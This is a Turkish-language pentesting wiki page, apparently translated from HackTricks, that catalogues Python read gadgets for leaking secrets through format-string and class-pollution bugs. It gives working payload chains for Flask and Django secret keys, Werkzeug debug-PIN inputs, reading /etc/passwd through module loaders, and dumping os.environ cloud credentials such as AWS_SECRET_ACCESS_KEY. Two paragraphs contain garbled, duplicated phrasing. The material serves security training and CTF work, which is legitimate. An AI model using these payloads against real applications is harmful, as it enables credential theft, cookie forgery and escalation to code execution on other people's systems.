# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Python Dahili Okuma Gadget'ları

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

[**Python Biçim Dizeleri**](bypass-python-sandboxes/index.html#python-format-string) veya [**Sınıf Kirlenmesi**](class-pollution-pythons-prototype-pollution.md) gibi farklı güvenlik açıkları, **Python'un dahili verilerini okumanıza olanak tanıyabilir ancak kod çalıştırmanıza izin vermez**. Bu nedenle bir sızma testi uzmanının, **hassas ayrıcalıklar elde etmek ve güvenlik açığının etkisini artırmak** için bu okuma izinlerinden olabildiğince yararlanması gerekir.

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask - Gizli anahtarı okuma

Bir Flask uygulamasının ana sayfasında muhtemelen bu **gizli anahtarın yapılandırıldığı** global **`app`** nesnesi bulunur.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

Bu durumda, [**Python korumalı alanlarını atlatma sayfasındaki**](bypass-python-sandboxes/index.html) **global nesnelere erişmek** için kullanılan herhangi bir gadget ile bu nesneye erişmek mümkündür.

**Güvenlik açığının farklı bir Python dosyasında olması** durumunda, ana dosyaya ulaşmak için dosyalar arasında gezinmenizi sağlayan bir gadget gerekir. Böylece global **`app.secret_key`** nesnesine erişebilir ve bu anahtarı bilerek [**ayrıcalıklarınızı yükseltebilirsiniz** ](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

[Bu yazıdaki](https://ctftime.org/writeup/36082) gibi bir yük:<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

**`app.secret_key` değerini okumak** için bu yükü kullanın. Orijinal hata yazma olanağı da sağlıyorsa (örneğin sınıf kirlenmesi), aynı yol bu değeri değiştirmek ve daha fazla ayrıcalığa sahip Flask çerezlerini imzalamak için kullanılabilir.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug - machine_id ve düğüm uuid'si

[**Bu yazıdaki yükleri kullanarak**](https://vozec.fr/writeups/tweedle-dum-dee/) **machine_id** ve düğüm **uuid** değerine erişebilirsiniz; bunlar, [**Werkzeug PIN'ini oluşturmak**](../../network-services-pentesting/pentesting-web/werkzeug.md) ve **hata ayıklama modu etkinse** Python konsoluna `/console` yolundan erişmek için gereken **özel bilgilerdir** :<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Web sayfasında bir **hata** oluşturarak **sunucunun yolu göstermesini** sağlayabilir ve böylece **sunucudaki `app.py` dosyasının yerel yolunu** öğrenebilirsiniz.

Güvenlik açığı farklı bir Python dosyasındaysa, ana Python dosyasındaki nesnelere erişmek için önceki Flask yöntemine bakın.

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django - SECRET_KEY ve ayarlar modülü

Django ayarları nesnesi, uygulama başlatıldığında `sys.modules` içinde önbelleğe alınır. Yalnızca okuma olanağıyla **`SECRET_KEY`**, yedek anahtarlar, veritabanı kimlik bilgileri veya imzalama tuzlarını sızdırabilirsiniz:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

Güvenlik açığı bulunan gadget başka bir modüldeyse, önce global değişkenlerde ilerleyin:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS`, mevcut `SECRET_KEY` kadar değerlidir: anahtarlar döndürülürken eski imzalı değerleri doğrulamaya devam ederler.<sup>[[1]](#references)</sup> Ayrıca, etkinin yalnızca çerez sahteciliğiyle mi sınırlı olduğunu yoksa daha ciddi bir sonuç doğurup doğurmadığını hızlıca belirlemek için `SESSION_ENGINE` ve `SESSION_SERIALIZER` değerlerini de sızdırın. Web üzerindeki etkiyle ilgili ayrıntılar için [**Django sızma testi sayfasına**](../../network-services-pentesting/pentesting-web/django.md) bakın.

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>Modül yükleyici gadget'ları - kaynak kodunu ve dosyaları okuma

Yüklenen Python modülleri genellikle bir `__loader__` tutar. Dosya tabanlı yükleyiciler çoğunlukla `get_source()` ve `get_data()` işlevlerini sunar. Bir modül nesnesine erişebildiğiniz ancak `open()` işlevine erişemediğiniz durumlarda bunlar, **salt okunur işlemler** için idealdir:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

Bu, **yapılandırma modüllerini, blueprint’leri, yardımcı dosyaları veya gizli rotaları** dökmek ve API anahtarlarını, DSN’leri, bayrak yollarını ya da ek gadget giriş noktalarını elde etmek için çok kullanışlıdır.

Yalnızca alt sınıf numaralandırmasına erişiminiz varsa, sabit bir indeks kullanmak yerine yükleyicide ada göre arama yapın:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>Üreteç / coroutine çerçevesi global değişkenleri

Bir üreteç/coroutine nesnesi oluşturabiliyor veya ona erişebiliyorsanız, çerçevesi **herhangi bir fonksiyon `__globals__` gadget’ına ihtiyaç duymadan** global değişkenleri sızdırabilir. Bu, yalnızca dunder adlarını engelleyip `gi_frame`, `ag_frame`, `cr_frame` veya `f_globals` gibi çerçeve özniteliklerini gözden kaçıran filtrelere karşı kullanışlıdır:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

Çerçeve global değişkenlerini elde ettikten sonra, diğer gadget’larda olduğu gibi devam edin (`sys.modules`, ayar nesneleri, `os.environ` vb.). Son dönemdeki sandbox kaçışlarında bu yöntem tekrar tekrar keşfediliyor; çünkü `gi_frame` ve `f_globals` dunder öznitelikleri değil ve çoğu zaman naif engelleme listelerinden kurtuluyor.

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>Yüklenmiş modüller üzerinden ortam değişkenleri / bulut kimlik bilgileri

Birçok jail hâlâ bir yerlerde `os` veya `sys` içe aktarıyor. Önceden içe aktarılmış `os` modülüne geçiş yapmak ve API belirteçleri, bulut anahtarları veya bayraklar içeren **ortam değişkenlerini** dökmek için erişilebilir herhangi bir fonksiyonun `__init__.__globals__` özniteliğini kötüye kullanabilirsiniz:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

Alt sınıf indeksi filtrelenmişse yükleyicileri kullanın:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

Ortam değişkenleri, salt okunur erişimden tam sistem ihlaline geçmek için gereken tek sırlar olur (bulut IAM anahtarları, veritabanı URL’leri, imzalama anahtarları vb.).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Django-Unicorn sınıf kirlenmesi (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), etkilenen sürümler `<0.61.0`) bileşen istekleri özel olarak hazırlanarak **sınıf kirlenmesine** olanak tanıyordu. `__init__.__globals__` gibi bir özellik yolu, bileşen modülünün global değişkenlerine ve içe aktarılmış modüllere erişebilirdi; güvenlik duyurusu, salt okunur bir istismar yerine Django’nun `SECRET_KEY` değerinin ve `os.environ` içindeki değerlerin üzerine yazılabildiğini gösteriyor; salt okunur bir istismar yerine.<sup>[[5]](#references)</sup> Ayrı bir hata aynı nesne grafiğine okuma erişimi sağlıyorsa, bu global değişkenler kod yürütmeye gerek kalmadan yapılandırma ve kimlik bilgilerini açığa çıkarabilir.

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>Zincirleme için gadget koleksiyonları

Yakın tarihli CTF’ler ve pyjail araştırmaları, yalnızca öznitelik erişimi ve alt sınıf numaralandırmasıyla oluşturulmuş güvenilir okuma zincirlerini ortaya koyuyor. [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker) gibi topluluk tarafından sürdürülen listeler, nesnelerden `__globals__`’a geçişte kullanabileceğiniz yüzlerce minimal gadget’ı katalogluyor, `sys.modules`’a ve sonunda hassas verilere ulaşmanızı sağlıyor.<sup>[[2]](#references)</sup> Ham alt sınıf indeksleri yerine **öznitelik/ad temelli aramaları** tercih edin; çünkü `os._wrap_close`, `FileLoader` ve `warnings.catch_warnings` gibi öğelerin konumu, Python sürümlerine ve içe aktarılan ek kütüphanelere göre değişir; vb. öğelerin konumu, Python sürümleri ve içe aktarılan ek kütüphaneler arasında değişir.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Django kriptografik imzalama belgeleri](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – Python sandbox gadget’ları vikisi](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / task manager / çözüm yazısı](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – FCSC 2023 çözüm yazısı](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [RCE, XSS, DoS ve kimlik doğrulama atlamasına yol açan Django-Unicorn sınıf kirlenmesi güvenlik açığı (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
